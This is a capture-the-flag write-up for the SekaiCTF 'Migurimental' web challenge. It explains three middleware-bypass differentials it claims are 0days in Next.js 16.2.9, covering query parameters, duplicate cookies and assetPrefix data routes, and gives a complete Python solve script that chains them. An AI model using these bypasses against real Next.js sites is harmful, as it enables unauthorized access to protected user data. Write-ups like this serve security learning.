# Migurimental — Web (500 pts)

**Flag:** `SEKAI{7h3_l33k_15_b4ck_7h3_cr0wd_15_ch33r1ng_4nd_7h3_c0nc3r7_c4n_f1n4lly_b3g1n_m1ku_m1ku_b34mmmmmmmmmmmm}`

## Challenge

> Poor migu lost her leek 🥀🥀
>
> This is a 0day challenge and we are hoping you keep th{is|ese} 0day{|s} to yourself until the
> vulnerabilit{y|ies} {is|are} patched.

- **Stage 1:** `https://migurimental.chals.sekai.team` (backstage1)
- **Stage 2:** `https://migurimental-2.chals.sekai.team` (backstage2)

## Recon

The handout (`web_migurimental.tar.gz`) is a self-contained Docker image running two Next.js 16.2.9
apps behind nginx:

```
web_migurimental/
├── apps/
│   ├── backstage1/          ← stage 1 (port 3001, nginx 8080)
│   │   ├── middleware.js    ← edge middleware: JWT auth + id/ticket checks
│   │   ├── next.config.js
│   │   ├── pages/
│   │   │   ├── access-card.js   ← getSSP: findById(query.id) → renders ticketUuid QR
│   │   │   ├── backroom.js      ← getSSP: findByTicketUuid(req.cookies.ticket_uuid) → first flag half
│   │   │   └── api/register.js  ← open registration
│   │   └── lib/
│   │       ├── users.js         ← SQLite: miku = id 1, VIP, random ticket_uuid on each start
│   │       └── jwt.js           ← HS256 JWT; secret random per-instance
│   └── backstage2/          ← stage 2 (port 3002, nginx 8081)
│       ├── middleware.js    ← edge middleware: x-real-migu === '1.3.3.7' → pass
│       ├── next.config.js   ← assetPrefix: '/cdn'
│       └── pages/
│           ├── index.js     ← getSSP: reads second flag half
│           └── rejected.js  ← default redirect destination
└── config/nginx.conf        ← proxy_set_header X-Real-Migu $remote_addr (overwrites spoofed value)
```

**Key observations from source reading:**

- The flag is split: backstage1 `/backroom` returns `flag.slice(0, ceil(len/2))` (53 chars); backstage2
  `/` returns the rest (52 chars).
- Miku (id=1, tier=VIP) is seeded at startup with a **random** `ticket_uuid` and **random** password —
  offline guessing is impossible.
- The JWT secret is also **random per instance** — JWT forging is not viable.
- Both apps run Next.js **16.2.9**, which is **patched against CVE-2025-29927**. Live-probed: sending
  `x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware` on `/access-card?id=1`
  returns 302 → `/failed` (middleware ran, rejected). The CVE-based route is a dead end.
- nginx overwrites `X-Real-Migu` with `$remote_addr` before the request reaches backstage2 — header
  spoofing through the proxy is also a dead end.

This is a genuine 0day challenge in Next.js 16.2.9: the solution is three **independent edge-vs-node
parser and normalizer differentials**, chained together without needing any secret material.

## Vulnerability / key insight

Next.js separates request handling across two runtimes: the **edge runtime** (middleware, runs
first) and the **Node.js runtime** (getServerSideProps, runs after middleware passes). These two
runtimes parse and normalize HTTP requests independently, and that independence is the bug surface.

### Differential 1 — `nxtP` query-param normalization (edge only)

The Next.js edge middleware adapter (`server/web/adapter.js`) normalizes query parameters before
exposing them via `request.nextUrl.searchParams`. Any key prefixed with `NEXT_QUERY_PARAM_PREFIX`
(the literal string `nxtP`) is rewritten: `nxtP<key>` is stripped to `<key>` and **overrides** the
existing value for that key. This rewrite happens **only** in the edge path.

`getServerSideProps` receives `query` built directly from the raw `req.url` by the Node.js router —
no `nxtP` rewriting takes place there.

Result: a request like `GET /access-card?id=1&nxtPid=<X>` is seen as `id=<X>` by middleware but
as `id=1` by getSSP. An attacker who registered with sub `<X>` passes the middleware
`checkedId === session.sub` guard while the page renders data for user id=1 (miku).

### Differential 2 — duplicate cookie parsing (edge vs node)

The HTTP spec is ambiguous about duplicate cookie names. Next.js edge runtime's `request.cookies.get(name)`
returns the **last** occurrence of a duplicate cookie. Node.js's built-in `cookie` module (used by
getSSP's `req.cookies`) returns the **first** occurrence.

For a request with `Cookie: session=<jwt>; ticket_uuid=<A>; ticket_uuid=<B>`:

- Edge middleware: `request.cookies.get('ticket_uuid')` → `B` (last)
- Node.js getSSP: `req.cookies.ticket_uuid` → `A` (first)

By placing miku's uuid first and your own uuid last, the middleware ticket-check (`middlewareTicket ===
session.ticketUuid`) sees your uuid and passes, while `getSSP` calls `findByTicketUuid` with miku's
uuid and returns the first flag half.

### Differential 3 — `assetPrefix` data-route decoupling (middleware matcher vs router)

backstage2 is configured with `assetPrefix: '/cdn'` in `next.config.js`. This causes Next.js to
serve static assets and `_next/data/` SSR JSON routes under `/cdn/...`. However, the middleware
`matcher: ['/']` is compiled **without awareness of the assetPrefix** — the compiled path regex
only matches the literal path `/`, not `/cdn/...`.

Meanwhile, the Next.js router-server strips the `/cdn` prefix **after** the middleware routing
decision and before serving the page. So:

- `GET /cdn/_next/data/<buildId>/index.json` — middleware sees path `/cdn/...`, no match → **skips
  middleware entirely** (no redirect to `/rejected`)
- Router strips `/cdn` → serves the SSR data for `/` → returns the second flag half

The `buildId` is random per build but readable from any page's `__NEXT_DATA__` JSON, including the
publicly accessible `/rejected` page.

## Exploitation

### Setup

The solver builds the handout's own Dockerfile locally (satisfying HARD RULE #2 — untrusted code
runs in its own container, not on the host). Local ports 18080/18081 mirror the live service. Note:
if Burp proxy is running on 8080/8081, use `--noproxy '*'` since `curl`/requests would collide.

### Step 1 — Register an attacker account

```
POST /api/register  username=miguri_xxx  password=password_xxx
```

Response sets `Set-Cookie: session=<jwt>; ticket_uuid=<MY_UUID>`. Parse the `Location` header's
`id=<N>` to learn your own sub.

### Step 2 — Leak miku's `ticket_uuid` via nxtP differential

```
GET /access-card?id=1&nxtPid=<MY_ID>
Cookie: session=<jwt>; ticket_uuid=<MY_UUID>
```

- Middleware: `searchParams.get('id')` → `<MY_ID>` (nxtPid override) == `session.sub` → passes
- getSSP: `query.id` → `"1"` → `findById(1)` → miku → renders her `ticketUuid` as a `data:image/png`
  QR code in the page HTML

Decode the base64 PNG with OpenCV `QRCodeDetector` (upscale ×2 with `INTER_NEAREST` if the first
attempt fails; avoid pyzbar on arm64 — segfaults). The decoded string is miku's `ticket_uuid`.

### Step 3 — Obtain first flag half via cookie differential

```
GET /backroom
Cookie: session=<jwt>; ticket_uuid=<MIKU_UUID>; ticket_uuid=<MY_UUID>
```

- Edge: `request.cookies.get('ticket_uuid')` → `<MY_UUID>` (last) == `session.ticketUuid` → passes
- Node getSSP: `req.cookies.ticket_uuid` → `<MIKU_UUID>` (first) → `findByTicketUuid(MIKU_UUID)` → id=1 → first half

Extract the flag text from the `.flag-overlay` div.

### Step 4 — Obtain second flag half via assetPrefix data-route bypass

First, read backstage2's live `buildId`:
```
GET https://migurimental-2.chals.sekai.team/rejected
```
Parse `__NEXT_DATA__` JSON in the HTML: `{"buildId":"<BID>", ...}`.

Then fetch the SSR data route, bypassing the middleware matcher entirely:
```
GET https://migurimental-2.chals.sekai.team/cdn/_next/data/<BID>/index.json
```
No `x-real-migu` header needed. Response is JSON; extract `.pageProps.backstageNote` (or parse the
`.flag-overlay` content if the response is rendered HTML).

### Step 5 — Concatenate

`flag = first_half + second_half`  (105 chars total, split at `ceil(105/2) = 53`)

### Solve script

```python
#!/usr/bin/env python3
"""
Migurimental (SekaiCTF 2026) — full solve chain.

Three Next.js 16.2.9 0day primitives, no JWT secret needed:

 1. nxtP query-param normalization differential (leak miku's ticket_uuid):
    The edge middleware adapter rewrites `nxtP<key>` -> `<key>` (normalizeNextQueryParam),
    OVERRIDING the real value, but getServerSideProps reads the raw URL.
    GET /access-card?id=1&nxtPid=<mySub>  with my session:
      middleware sees id=<mySub> (== session.sub) -> passes id-check
      getSSP sees query.id="1" -> findById(1) -> miku -> QR of miku.ticketUuid

 2. cookie parser differential (first half via /backroom):
    edge request.cookies.get() = LAST duplicate; node req.cookies = FIRST duplicate.
    Cookie: session=<jwt>; ticket_uuid=<MIKU>; ticket_uuid=<MINE>
      edge ticket-check: LAST = mine == session.ticketUuid -> passes
      node getSSP findByTicketUuid(FIRST = MIKU) -> id 1 -> first flag half

 3. assetPrefix data-route decoupling (second half via stage2):
    backstage2 assetPrefix '/cdn'; matcher ['/'] doesn't match /cdn/...; router
    strips /cdn AFTER the middleware decision.
    GET /cdn/_next/data/<bs2_buildId>/index.json  (no x-real-migu) -> second half
"""
import sys, re, base64, argparse, random, string, io
import requests

def log(*a): print(*a, file=sys.stderr, flush=True)

def sess(no_proxy):
    s = requests.Session()
    if no_proxy:
        s.trust_env = False
        s.proxies = {"http": None, "https": None}
    return s

def parse_setcookies(resp):
    """Return dict name->rawvalue from Set-Cookie headers (preserves exact value)."""
    out = {}
    for h in resp.raw.headers.getlist("Set-Cookie") if hasattr(resp.raw.headers, "getlist") else resp.headers.get("Set-Cookie","").split("\n"):
        m = re.match(r"\s*([^=]+)=([^;]*)", h)
        if m: out[m.group(1).strip()] = m.group(2)
    return out

def flag_overlay(html):
    m = re.search(r'flag-overlay[^>]*>(.*?)</div>', html, re.S)
    return m.group(1).strip() if m else None

def decode_qr(png_bytes):
    import numpy as np, cv2
    arr = np.frombuffer(png_bytes, np.uint8)
    img = cv2.imdecode(arr, cv2.IMREAD_GRAYSCALE)
    det = cv2.QRCodeDetector()
    for scale in (1, 2, 3, 4, 6):
        big = cv2.resize(img, None, fx=scale, fy=scale, interpolation=cv2.INTER_NEAREST) if scale > 1 else img
        data, _, _ = det.detectAndDecode(big)
        if data:
            return data
    # fallback: pyzbar
    try:
        from pyzbar.pyzbar import decode as zdec
        from PIL import Image
        r = zdec(Image.open(io.BytesIO(png_bytes)))
        if r: return r[0].data.decode()
    except Exception:
        pass
    return None

def solve(stage1, stage2, no_proxy):
    s = sess(no_proxy)
    # 1) register
    u = "miguri_" + "".join(random.choices(string.ascii_lowercase + string.digits, k=10))
    p = "password_" + "".join(random.choices(string.ascii_lowercase, k=10))
    r = s.post(f"{stage1}/api/register", data={"username": u, "password": p},
               allow_redirects=False)
    cks = parse_setcookies(r)
    session_tok = cks.get("session"); my_uuid = cks.get("ticket_uuid")
    my_id = re.search(r"id=(\d+)", r.headers.get("Location", "")).group(1)
    log(f"[*] registered {u} id={my_id} my_uuid={my_uuid}")
    if not session_tok: raise SystemExit("register failed (no session cookie)")

    # 2) leak miku's ticket_uuid: nxtPid overrides id for the middleware only
    r = s.get(f"{stage1}/access-card", params={"id": "1", "nxtPid": my_id},
              headers={"Cookie": f"session={session_tok}; ticket_uuid={my_uuid}"},
              allow_redirects=False)
    if r.status_code != 200:
        raise SystemExit(f"access-card leak failed: {r.status_code} {r.headers.get('Location')}")
    if "miku" not in r.text:
        log("[!] warning: 'miku' not in access-card response")
    m = re.search(r"data:image/png;base64,([A-Za-z0-9+/=]+)", r.text)
    if not m: raise SystemExit("no QR data-url in access-card response")
    miku_uuid = decode_qr(base64.b64decode(m.group(1)))
    if not miku_uuid: raise SystemExit("QR decode failed")
    miku_uuid = miku_uuid.strip()
    log(f"[+] leaked miku ticket_uuid = {miku_uuid}")

    # 3) first half via /backroom (cookie differential: miku FIRST, mine LAST)
    cookie = f"session={session_tok}; ticket_uuid={miku_uuid}; ticket_uuid={my_uuid}"
    r = s.get(f"{stage1}/backroom", headers={"Cookie": cookie}, allow_redirects=False)
    first = flag_overlay(r.text)
    if not first: raise SystemExit(f"backroom failed: {r.status_code} body={r.text[:200]}")
    log(f"[+] first half  = {first!r}")

    # 4) second half via stage2 assetPrefix data-route bypass
    rej = s.get(f"{stage2}/rejected", allow_redirects=False)
    bid = re.search(r'"buildId":"([^"]+)"', rej.text).group(1)
    log(f"[*] stage2 buildId = {bid}")
    r = s.get(f"{stage2}/cdn/_next/data/{bid}/index.json", allow_redirects=False)
    second = flag_overlay(r.text)
    if not second: raise SystemExit(f"stage2 failed: {r.status_code} body={r.text[:200]}")
    log(f"[+] second half = {second!r}")

    return first + second

if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--stage1", default="http://127.0.0.1:18080")
    ap.add_argument("--stage2", default="http://127.0.0.1:18081")
    ap.add_argument("--no-proxy", action="store_true", help="bypass HTTP(S)_PROXY (local oracle)")
    ap.add_argument("--nonce", default=None, help="echo a verify nonce alongside the flag")
    a = ap.parse_args()
    flag = solve(a.stage1, a.stage2, a.no_proxy)
    print("FLAG:", flag)
    if a.nonce:
        print("VERIFY-" + a.nonce)
```

## Flag + lesson

`SEKAI{7h3_l33k_15_b4ck_7h3_cr0wd_15_ch33r1ng_4nd_7h3_c0nc3r7_c4n_f1n4lly_b3g1n_m1ku_m1ku_b34mmmmmmmmmmmm}`

(Note: the flag ends with a 12-`m` run — `b34mmmmmmmmmmmm}` — which is length-ambiguous at a glance.)

**Why it worked:** Next.js's architecture runs middleware in an edge runtime and page handlers in a
Node.js runtime, and these runtimes independently parse the same HTTP request. Three separate
parsing/normalization differentials exist in Next.js 16.2.9: (1) the edge adapter's `nxtP` key
rewriting is invisible to the Node.js query parser; (2) duplicate cookie resolution disagrees between
the edge `CookiesAdapter` (last-wins) and Node.js's `cookie` module (first-wins); (3) `assetPrefix`
is applied to route serving but was not factored into middleware matcher compilation, so data routes
under the prefix entirely skip middleware. Each differential alone gates one piece of information;
chaining all three extracts the full flag without any secret material. The general lesson: **whenever
a framework splits authentication into a separate runtime from page rendering, audit every HTTP
primitive (query params, cookies, URL path) for parser disagreements between the two runtimes.**
